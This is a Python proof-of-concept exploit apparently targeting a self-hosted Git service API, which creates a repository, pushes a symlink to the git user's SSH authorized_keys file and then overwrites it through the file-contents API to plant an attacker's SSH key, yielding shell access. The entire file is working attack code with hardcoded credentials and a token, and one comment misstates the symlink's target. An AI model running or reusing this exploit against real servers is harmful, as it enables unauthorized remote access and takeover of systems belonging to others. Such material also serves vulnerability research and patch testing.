import requests
import os
import base64

username = "rce"
password = "rce"
base = "http://localhost:3000"
pat = "91075884a2d98a817065996cf1585865411af0cf"
ssh_key = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIM8Ae0ZMY1YSm1cyR1iqy2V3VIUYeyBGbWutkH4Xcx5/ hehe"

# Session
session = requests.Session()
session.headers.update({"Authorization": f"token {pat}"})

# Create repo
repo_name = "rce" + os.urandom(4).hex()
r = session.post(f"{base}/api/v1/user/repos", json={ "name": repo_name })
if r.status_code != 201:
    print("[-] Failed to create repo:", r.text)
    exit(1)
print(f"[+] Repository {repo_name} created. (base url: {base}/{username}/{repo_name})")

# Generate GIT URL with credentials:
git_url = f"{base.split('://')[0]}://{username}:{password}@{base.split('://')[1]}/{username}/{repo_name}.git"

# Push symlink to .ssh/authorized_keys via git
os.mkdir("repo")
os.system("ln -s /home/git/.ssh/authorized_keys repo/symlink")  # Create symlink to .git/config
os.system("git init repo")
os.system("git -C repo add symlink")
os.system('git -C repo commit -m "Initial commit"')
os.system(f"git -C repo remote add origin {git_url}")
os.system("git -C repo push -u origin master")
os.system("rm -rf repo")

r = session.put(
    f"{base}/api/v1/repos/{username}/{repo_name}/contents/symlink",
    json={
        "message": "Symlink",
        "content": base64.b64encode(ssh_key.encode()).decode(),
        "branch": "master",
        "sha": ""
    }
)
if r.status_code != 201:
    print("[-] Failed to modify symlink file:", r.text)
    exit(1)
print(f"[+] Modified symlink file:", r.status_code, r.text)

